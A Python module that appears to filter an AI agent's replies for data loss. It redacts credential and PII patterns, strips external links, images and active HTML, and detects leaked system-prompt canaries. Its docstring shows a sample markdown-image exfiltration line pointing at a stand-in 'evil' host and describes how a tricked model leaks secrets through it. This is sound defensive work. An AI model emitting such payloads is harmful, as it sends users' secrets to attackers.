"""Output-side data-loss prevention.

Runs on everything the agent says back to the user:
  * redacts credentials and obvious PII,
  * strips external links, images and active HTML (a classic data-exfiltration channel: the model
    is tricked into emitting ![x](https://evil/?d=SECRET) and the client fetches it),
  * detects leakage of the per-run canary that is planted in the system prompt.
"""

import base64
import re
from dataclasses import dataclass, field
from urllib.parse import urlparse

SECRET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("jwt", re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")),
    ("aws_access_key", re.compile(r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b")),
    ("private_key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----(?:.*?-----END [A-Z ]*PRIVATE KEY-----)?", re.S)),
    ("api_key", re.compile(r"\b(?:sk-ant-|sk-live-|sk_live_|sk-proj-|sk-)[A-Za-z0-9_-]{16,}")),
    ("github_token", re.compile(r"\bgh[pousr]_[A-Za-z0-9]{30,}")),
    ("slack_token", re.compile(r"\bxox[abprs]-[A-Za-z0-9-]{10,}")),
    ("password_hash", re.compile(r"\$argon2(?:id|i|d)\$\S{20,}")),
    (
        "assigned_secret",
        re.compile(
            r"\b(?:api[_-]?key|secret|token|passwd|password|pwd|access[_-]?key)\b\s*[:=]\s*['\"]?[^\s'\",;]{8,}", re.I
        ),
    ),
]
_CARD = re.compile(r"\b(?:\d[ -]?){12,18}\d\b")
_SSN = re.compile(r"\b\d{3}-\d{2}-\d{4}\b")
_MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_MD_LINK = re.compile(r"\[([^\]]*)\]\(\s*([^)\s]*)[^)]*\)")
_URL = re.compile(r"(?:https?:)?//[^\s<>\"')\]]+|\b(?:javascript|data|vbscript):[^\s)]+", re.I)
_ACTIVE_HTML = re.compile(r"<\s*(?:img|script|iframe|object|embed|link|style|form|input)\b[^>]*>", re.I)


@dataclass
class DlpResult:
    text: str
    findings: list[str] = field(default_factory=list)


def _luhn(digits: str) -> bool:
    total = 0
    for i, ch in enumerate(reversed(digits)):
        d = int(ch)
        if i % 2:
            d = d * 2 - 9 if d * 2 > 9 else d * 2
        total += d
    return total % 10 == 0


def _host_allowed(url: str, allowed: tuple[str, ...]) -> bool:
    if url.lower().startswith(("javascript:", "data:", "vbscript:")):
        return False
    host = (urlparse(url if "//" in url[:8] else "//" + url).hostname or "").lower()
    return any(host == a or host.endswith("." + a) for a in allowed)


def redact(text: str, *, allowed_hosts: tuple[str, ...] = ()) -> DlpResult:
    findings: list[str] = []

    def sub(pattern: re.Pattern[str], repl, kind: str, s: str) -> str:
        new, n = pattern.subn(repl, s)
        if n:
            findings.append(kind)
        return new

    for kind, pat in SECRET_PATTERNS:
        text = sub(pat, f"[REDACTED:{kind}]", kind, text)

    def card(m: re.Match[str]) -> str:
        digits = re.sub(r"\D", "", m.group())
        return "[REDACTED:card]" if 13 <= len(digits) <= 19 and _luhn(digits) else m.group()

    before = text
    text = _CARD.sub(card, text)
    if text != before:
        findings.append("card")
    text = sub(_SSN, "[REDACTED:ssn]", "ssn", text)

    text = sub(_MD_IMAGE, "[image removed]", "markdown_image", text)
    text = sub(_ACTIVE_HTML, "[html removed]", "active_html", text)

    def md_link(m: re.Match[str]) -> str:
        label, dest = m.group(1), m.group(2)
        if dest.startswith(("#", "/")) and not dest.startswith("//"):
            return m.group()  # relative links are harmless
        return m.group() if _host_allowed(dest, allowed_hosts) else f"{label} [link removed]"

    before = text
    text = _MD_LINK.sub(md_link, text)
    if text != before:
        findings.append("external_link")

    def url(m: re.Match[str]) -> str:
        return m.group() if _host_allowed(m.group(), allowed_hosts) else "[link removed]"

    before = text
    text = _URL.sub(url, text)
    if text != before:
        findings.append("external_url")
    return DlpResult(text=text, findings=sorted(set(findings)))


def _squash(s: str) -> str:
    return re.sub(r"[^a-z0-9]", "", s.lower())


def contains_canary(text: str, canary: str) -> bool:
    """True if the system-prompt canary appears in `text`, even re-spaced or base64-encoded."""
    if _squash(canary) in _squash(text):
        return True
    for variant in (base64.b64encode(canary.encode()).decode(), base64.urlsafe_b64encode(canary.encode()).decode()):
        if variant.rstrip("=") in text:
            return True
    return canary.encode().hex() in text.lower()
